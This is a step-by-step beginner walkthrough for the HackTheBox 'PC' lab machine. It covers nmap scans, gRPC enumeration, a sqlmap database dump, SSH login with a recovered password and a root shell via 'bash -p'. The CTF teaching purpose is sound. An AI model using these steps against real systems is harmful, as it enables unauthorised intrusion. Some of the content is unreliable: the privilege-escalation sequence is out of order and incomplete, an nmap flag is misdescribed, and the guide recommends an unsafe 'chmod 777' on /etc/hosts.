Hacking Instructions for Beginners. 

_While writing this guide, I considered the questions my mom would ask if she were to follow the steps. "Which version should I download?",  "What does that command mean?", "But what if it has that parameter?", "It (terminal) is asking me something, should I type 'y' or 'n'?", "How do I know if it's a flag?" and so on._  

_This guide is designed to understand the technical aspects of the challenge and guide you through the steps to solve it._  

_However, it's important to remember that hacking is not just about following commands. It's about developing your logical thinking and hacking skills. So while this guide provides a foundation, don't forget to explore additional resources and articles that delve into problem-solving techniques._  

## Prerequisites

[Install Oracle VM VirtualBox and Kali Linux virtual machine](https://github.com/women4cyber/htb/wiki/How-to-Install-Kali-Linux-using-VirtualBox)  
[Connect to the HackTheBox VPN](https://github.com/women4cyber/htb/wiki/Getting-Started-with-HackTheBox)  

## Step 1: Accessing HackTheBox PC Machine  

1. Start by visiting the [HackTheBox PC machine](https://app.hackthebox.com/machines/PC) website.

<img width="500" alt="htb_pc_main1" src="https://github.com/women4cyber/htb/assets/136072168/2d1b5268-f061-4a44-ac44-3299c7126e78">  

2. If the PC Machine is offline, press the '**Join Machine**' button.  

<img width="500" alt="htb_pc_main2" src="https://github.com/women4cyber/htb/assets/136072168/8135329f-5daf-42a6-ba0a-2cb54736c2e3">  

Once you join the machine, you will be provided with the IP address of the PC Machine, which is '**10.10.11.214**'.  

## Step 2: Gathering Information with Nmap

> **Nmap** is a powerful network scanning tool that can help us discover open ports, services, and vulnerabilities on a target machine. Nmap is pre-installed in Kali Linux.

1. Launch Oracle VM VirtualBox and start the Kali Linux virtual machine (default username "kali" and password "kali"). 
2. Open a terminal in Kali Linux.
Run the following command to perform a TCP port scan with service version detection and default scripts against the target IP address.   
This command will provide you with information about the open ports, services running on those ports, and potential vulnerabilities.  

<pre><code>nmap -sT -Pn -sCV --top-ports 100 10.10.11.214</code></pre> 
<img width="500" alt="nmap1" src="https://github.com/women4cyber/htb/assets/136072168/661609f9-6535-4912-82be-9ee6ba1683e6">  

> **Note:** 
> * `nmap`: Nmap is a network scanning tool.  
> * `-sT`: Performs a TCP scan, which sends TCP SYN packets to the target ports to check for open ports.  
> * `-Pn`: Skips host discovery and assumes the target is online.  
> * `-sCV`: Enables version detection and default script scanning, which provides information about the services running on the target.  
> * `--top-ports 100`: Scans the top 100 most common ports on the target.  

Additionally, you can run a simpler version of the command without specifying the top ports.  
This will perform a scan against all ports, which might take longer but provides more comprehensive results.

<pre><code>nmap -sT -Pn -sCV 10.10.11.214</code></pre>  

> **Note:**
> Use the **right arrow** to complete Kali Linux suggestion.  
> <img width="500" alt="terminal_autocomplete" src="https://github.com/women4cyber/htb/assets/136072168/1a6365d9-9cd0-491b-bab5-84851d9c9ad3"> 

Run the following command to perform a TCP scan on all ports with aggressive timing and version detection:  

<pre><code>nmap -Pn -p- -T4 10.10.11.214</code></pre>  

<img width="500" alt="nmap3" src="https://github.com/women4cyber/htb/assets/136072168/e59b0369-53d7-4540-a66e-5cf054cfcb4b">. 


> **Note:**. 
> * `-p-`: Scans all ports  
> * `-T4`: Sets aggressive timing template  
  
**50051** is the default port for the gRPC channel 

> ## Optional: Step 3: Add PC Machine IP address to hosts.   
> 
> In some cases, you might need to modify system files to proceed with the exploitation process. Changing permissions on a file can allow you to make necessary modifications.  
>
> <img width="500" alt="hosts2" src="https://github.com/women4cyber/htb/assets/136072168/ec98de6b-ace0-4390-b737-50ee67303d5d">  
>
> Run the following command to change the permissions on the `/etc/hosts` file:  
> 
> <pre><code>sudo chmod -R 777 /etc/hosts</code></pre>  
> 
> <img width="500" alt="hosts3" src="https://github.com/women4cyber/htb/assets/136072168/10e762dd-060d-4e54-8770-d313ff696c07">  
> 
> **Note:**
> * `sudo`: Runs the command with administrative privileges.  
> * `chmod -R 777`: This command grants read, write, and execute permissions to all users on the system.  
> 
> Include the '**10.10.11.214**' IP address of the PC Machine to `hosts` file (e.g. '10.10.11.214    htb-pc) and save the file.  
> 
> <img width="400" alt="hosts4" src="https://github.com/women4cyber/htb/assets/136072168/41e41142-cb4f-4ee7-853c-a3fcbf5e32a8">
> 
> The same command as in the previous step, but now you can use `htb-pc` instead of typing full IP address:  
>
> <pre><code>nmap -Pn -p- -T4 htb-pc</code></pre>  
>
> <img width="500" alt="hosts5" src="https://github.com/women4cyber/htb/assets/136072168/cfc726be-f81b-4d1e-abba-c63782dd7210">. 
>
  
## Step 4: Service Enumeration
Service enumeration helps us gather information about specific services running on the target machine, such as their versions and potential vulnerabilities.  
Run the following command to scan a specific port (e.g., port 50051) on the target machine and retrieve service version information:  
 
<pre><code>nmap -p 50051 -sV -sC -Pn htb-pc</code></pre>   

## Step 5: Installing grpcui and grpcurl

To interact with gRPC services, we can use the grpcui and grpcurl tools.  

`grpcui` is a command-line tool used to interactively explore gRPC services. It provides a **web UI** that allows you to make gRPC requests and view the service definition.  
It can be helpful when working with gRPC APIs.
  
`grpcurl` is a command-line tool for making gRPC requests directly **from the terminal**. It allows you to interact with gRPC servers, send requests, and inspect the responses.  
It is useful for testing and debugging gRPC services.  

1. To check if grpcui and grpcurl are installed in Kali Linux, you can run the following commands:  

<pre><code>grpcui --version</code></pre>  
<pre><code>grpcurl --version</code></pre>  

<img width="300" alt="grpcui__grpcurl_versions1" src="https://github.com/women4cyber/htb/assets/136072168/19aec0f8-a514-45ce-8ec4-f00b82df25ea">  

If you see the message grpcui: command not found, it means that grpcui is not installed.
Similarly, if you see the message grpcurl: command not found, it means that grpcurl is not installed.

2. Download the grpcui and grpcurl binaries. You can visit the GitHub releases page for each tool and download the appropriate binary for your system:  
* [grpcui GitHub releases](https://github.com/fullstorydev/grpcui/releases). 
* [grpcurl GitHub releases](https://github.com/fullstorydev/grpcurl/releases) 

<img width="300" alt="grp_downloads" src="https://github.com/women4cyber/htb/assets/136072168/42d6b9c3-0d30-476a-9c07-3a80623e6d01">. 

> **Note:** 
> Command to check your Kali Linux version:  
> <pre><code>uname -m</code></pre>  
> <img width="300" alt="linux_version" src="https://github.com/women4cyber/htb/assets/136072168/cf2d1abe-a8b6-4c7c-b325-c4f3da19f469">  
>  
>  * `uname`: is used to retrieve certain system information from a Linux OS.  
>  * `-m`: provides the machine hardware name or architecture   

3. Once downloaded, unzip the downloaded files. You can do this by navigating to the directory where the downloaded files are located and running unzip

<pre><code>cd /home/kali/Downloads</code></pre>  
<pre><code>ls</code></pre>  

<img width="500" alt="cd_ls_downloads" src="https://github.com/women4cyber/htb/assets/136072168/f25430f9-fd32-4ddb-b13e-9facf4e0c0b6">   
  
> **Note:**  
> * `cd`: is used to change the current working directory to the specified directory path  
> * `ls`: is used to list the files and directories in the current directory. 

<pre><code>tar -xzf [filename]</code></pre> 
e.g. 
<pre><code>tar -xzf grpcurl_1.8.7_linux_x86_64.tar.gz</code></pre>. 

> **Note:**  
> * `tar`: is used to create, view, extract, and manipulate archive files in the tar format 
> * `-xzf`: -x option tells tar to extract the files, the -z option indicates that the input file is compressed with gzip, and the -f option specifies the input file   

<img width="500" alt="unzip_grpcurl" src="https://github.com/women4cyber/htb/assets/136072168/d6cca25f-ce07-4280-a6ee-1dce2db24790">.    
<img width="300" alt="unzip_grpcui_grpcurl2" src="https://github.com/women4cyber/htb/assets/136072168/50c3eb08-e0f1-4414-8c14-cd8fdb024fc7">  

4. Move the `grpcui` and `grpcurl` binaries to a directory in your system's PATH. For example, you can move them to the `/usr/local/bin` directory using the following commands:

<pre><code>sudo mv grpcui /usr/local/bin/</code></pre>  
<pre><code>sudo mv grpcurl /usr/local/bin/</code></pre> 

<img width="300" alt="move_grpcui_grpcurl" src="https://github.com/women4cyber/htb/assets/136072168/1d062110-a1c4-41ac-96f1-2b642c46c804">. 

5. Make the binaries executable by running the following commands:
shell

<pre><code>sudo chmod +x /usr/local/bin/grpcui</code></pre>  
<pre><code>sudo chmod +x /usr/local/bin/grpcurl</code></pre>
  
<img width="300" alt="executable_grp" src="https://github.com/women4cyber/htb/assets/136072168/22e15260-8ede-4c63-a7f2-df2a6d04e10d">  

> **Note:**  
> * `chmod`: is used to change the permissions of files and directories (one more example in optional step 3) 
> * `+x`: is used for setting the executable permission for the file or directory. The + symbol signifies adding permissions, and x represents the executable permission.    

6. Verify the installation by running the respective version commands again:  

<pre><code>grpcui --version</code></pre>  
<pre><code>grpcurl --version</code></pre>  

<img width="300" alt="grp_version2" src="https://github.com/women4cyber/htb/assets/136072168/ac82a919-15a7-48d4-9788-7689093a3b04">. 

If everything is installed correctly, you should see the version information for grpcui and grpcurl without any error messages.  
Now you can proceed with using these tools for interacting with gRPC services.  

7. Log in via grpcui. 

<pre><code>grpcui -plaintext htb-pc:50051</code></pre>  

<img width="300" alt="grpcui_launc" src="https://github.com/women4cyber/htb/assets/136072168/b3119494-f92c-4d45-8345-d8ab4342f8c7">. 

<img width="500" alt="grpcui_login" src="https://github.com/women4cyber/htb/assets/136072168/9b40adee-2eae-4fcb-97f3-cb25e0f0788c">








_For creating user the name and password can be used random, I use the name: cyber and the password cyber_

_I have to create twice the same user to log in successfully, I do not know the root cause of this issue. So if you cannot log in or log in with `-v` parameter, recreate the user with the same name and password._

## Step 6: Sql injection

<pre><code>sqlmap -r payload.req --dump</code></pre>

<img width="500" alt="sqlmap1" src="https://github.com/women4cyber/htb/assets/136072168/1a997948-63b4-4a9c-a637-c96ec6c82093">.  
<img width="500" alt="sqlmap2" src="https://github.com/women4cyber/htb/assets/136072168/7d31db32-82ab-4d19-b4fa-5b514e8ea9a7">.  
<img width="500" alt="sqlmap3" src="https://github.com/women4cyber/htb/assets/136072168/eb0bfa50-048a-43ae-83d7-5f121791cfcf">.  
<img width="500" alt="sglmap4" src="https://github.com/women4cyber/htb/assets/136072168/8928586a-e22a-4ffc-add0-dc5382e185e5">. 

## Step 7: Login as a user and find the user flag

1. Open a terminal and execute the following command to log in as the user `sau` via SSH using the password from the previous step '**HereIsYourPassWord1431**':  

<pre><code>ssh sau@htb-pc</code></pre>  

<img width="300" alt="login_sau" src="https://github.com/women4cyber/htb/assets/136072168/7c1eaf19-7e6a-4e88-973d-5d0d910628bb">  

If you are logging in for the first time, you may see a message asking you to confirm the authenticity of the host. The message will display the host's fingerprint and ask if you want to continue connecting. Type `yes` to proceed.  
> e.g.
> The authenticity of host 'htb-pc (10.10.11.214)' can't be established.  
> EDXXX key fingerprint is xxx.  
> This key is not known by any other names  
> Are you sure you want to continue connecting (yes/no/[fingerprint])?

2. Once logged in, you can check the files in the user's directory by running the following command:

<pre><code>ls /home/sau</code></pre>. 
<img width="300" alt="get_user_txt" src="https://github.com/women4cyber/htb/assets/136072168/28a5c14a-7382-448b-84fe-e4c87c5a7cb8"> 

Look for the user flag file, it can be `.txt` format.  

3. To view the contents of the user.txt file and retrieve the user flag, use the cat command:

<pre><code>cat /home/sau/user.txt</code></pre> 

<img width="300" alt="terminal_get_user_flag_hash" src="https://github.com/women4cyber/htb/assets/136072168/a8cdbb65-bb0e-46b2-90a9-a3ab2a3b1b2f">. 

> **Note:**  
> * `cat`: is used to concatenate and display the contents of files. The name 'cat' stands for 'concatenate'  
 
_You successfully retrieved the user flag_

## Step 8: Submit 'User Own' Flag  

1. Copy the flag hash from your terminal. The flag hash will look something like this: 04d2f13d1b2a5624c9f945b4c4979c0a. This hash represents your achievement in obtaining user-level access on the machine.  

2. Open the [HackTheBox PC machine](https://app.hackthebox.com/machines/PC) website.  
On the PC machine page, locate the section for submitting flags (press 'Submit Flag')

<img width="500" alt="htb_submit_flag" src="https://github.com/women4cyber/htb/assets/136072168/722fb926-9c0c-43a8-b1d7-256d57daae46">. 

3. Enter the flag hash you copied from the terminal into the input field on the submission form.  
Rate the difficulty of the machine based on your experience.  
Once you have entered the flag hash and rated the difficulty, click on the 'Submit Flag' button to submit your achievement.  

<img width="300" alt="submit_user_glag" src="https://github.com/women4cyber/htb/assets/136072168/45dd8f07-5100-4668-8c60-457f5dadc745">.  
 
<img width="500" alt="check_user_flag" src="https://github.com/women4cyber/htb/assets/136072168/cedf5716-b66e-4cda-aeff-89a7038c73f2">. 


_'User Own' flag confirms that you have completed the user-level objectives and obtained access to the machine as a regular user._  

## Step 9: Using linpeas.sh

1. Check if you have the linpeas.sh script on your system. You can use the following command:  

<pre><code>sudo find / -name linpeas.sh 2>/dev/null</code></pre>  

<img width="300" alt="find_linpeas" src="https://github.com/women4cyber/htb/assets/136072168/242a460e-d039-4eaa-8ef6-7af4be3bcaaa">  

If the script is present on your system, the command will display the path to the linpeas.sh file.

> **Note:**  
> * `find`: is used to search for files or directories  
> * `/`: specifies the starting point of the search, which is the root directory  
> * `.sh`: format refers to shell scripts, indicating that they are written in a shell scripting language
> * `2>/dev/null`: is used to suppress error messages to the special file /dev/null, effectively discarding them and suppressing their display in the terminal.  

2. Download the linpeas.sh script from the following link: [linpeas.sh](https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh).  

3. Open your terminal and navigate to the directory where the script was downloaded. e.g.:  

<pre>cd /home/kali/Downloads<code></code></pre>  

4. Verify that the `linpeas.sh` file is present in the directory by listing the files:  

<pre><code>ls</code></pre>  

5. Move the `linpeas.sh` script to the `/usr/local/bin/` directory using the following command:  

<pre><code>sudo mv linpeas.sh /usr/local/bin/</code></pre>  

6. Change the permissions of the linpeas.sh script to make it executable by running:  

<pre><code>sudo chmod +x /usr/local/bin/linpeas.sh</code></pre>. 

<img width="300" alt="terminal_install_linpeas" src="https://github.com/women4cyber/htb/assets/136072168/e56dd8c1-6437-4426-b993-ef346a3efaff">.  

## Step 10: Escalate rights

1. Check the active network connections and listening ports on the system. This command helps us identify which network connections are currently active and which ports are being used.  

<pre><code>netstat -ntlp</code></pre>. 

> **Note:**  
> * `netstat`: is a command-line tool used to display network statistics, including active network connections and listening ports. 
> * `-ntlp`: are options used to specify the display format and filter the output. `-n` disables hostname resolution, `-t` limits the output to TCP connections, and `-lp` shows listening processes with their associated PIDs/program names
  
Step 2: Search for **setuid** (set user identity) files, find files with special permissions that allow them to be executed with higher privileges:

<pre><code>find / -perm -u=s -type f 2>/dev/null</code></pre>

> **Note:**  
> * `-perm -u=s`: specifies the permissions to match. `-u=s` filters files with the setuid (suid) permission. 
> *  `-type f`: filters only regular files (excluding directories).  

3. Viewing the Contents of a File
To display the contents of a file named "root.txt":

<pre><code>cat root.txt</code></pre>
Reason: This command allows us to read the content stored within the file and view its information.

4. Gaining Root Privileges
To switch to the root user and gain administrative privileges:

<pre><code>usr/bin/bash -p</code></pre>
Reason: This command starts a new shell session with root privileges, enabling us to perform administrative tasks.

5. Check the Current User to confirm that you have successfully switched to the root user

<pre><code>whoami</code></pre>

> **Note:**  
> * `whoami`: is used to print the effective username of the current user.  

6. Navigating to the root user's home directory, where important system files and configurations can be found.

<pre><code>cd /root</code></pre>  

View the files and directories located in the root user's home directory:

<pre><code>ls</code></pre>  

8. View the Contents of the "root.txt" file and retrieve the user flag

<pre><code>cat root.txt</code></pre>. 

<img width="500" alt="root_rights1" src="https://github.com/women4cyber/htb/assets/136072168/894295ca-9490-4d9d-9262-519e6af440e2">.  
<img width="500" alt="root_rights2" src="https://github.com/women4cyber/htb/assets/136072168/de480eee-90ba-4ba2-8df3-e1b8b1fae523">.  
<img width="500" alt="root_rights3" src="https://github.com/women4cyber/htb/assets/136072168/4b96211e-17af-4830-aa5c-1f683fe9bfe7">  

## Step 11: Submit 'System Own' Flag   

_Steps the same as for Submit 'User Own' Flag_

1. Copy the flag hash from your terminal. This flag hash represents your achievement in obtaining system-level access on the machine. It will look something like this: bd521b06ffb88aa3d7da1b5c131f0740 

2. Open the [HackTheBox PC machine](https://app.hackthebox.com/machines/PC) website. Navigate to the PC machine page.
Locate the section for submitting flags. This is labeled as 'Submit Flag'.  

<img width="500" alt="htb_check_system" src="https://github.com/women4cyber/htb/assets/136072168/39898a82-64b7-457e-9369-7a12494dc153">. 

3. In the submission form, enter the flag hash that you copied from the terminal into the input field.  
Rate the difficulty of the machine based on your experience. Click on the 'Submit Flag' button to submit your achievement.  

<img width="300" alt="submit_system_flag" src="https://github.com/women4cyber/htb/assets/136072168/0482996c-77b4-48c3-929f-0d82379ec482">. 
  
<img width="300" alt="check_system_flag" src="https://github.com/women4cyber/htb/assets/136072168/050e2135-c43a-4349-8da7-e70fac1c24d2">  

_The successful submission of the 'System Own' flag confirms that you have completed the system-level objectives and obtained access to the machine with elevated privileges._ 

## Articles: How to hack PC Machine:

[HTB_PC](https://qing3feng.github.io/2023/05/29/HTB%20PC/) _I read with 'Chrome translate page'_  
[[HTB] PC](https://velog.io/@jjs9366/HTB-PC)  
[PC](https://htb.linuxsec.org/machine-writeups/pc)  
[HackTheBox Writeup — PC](https://dickytrianza.medium.com/hackthebox-writeup-pc-b787db46f82b). 
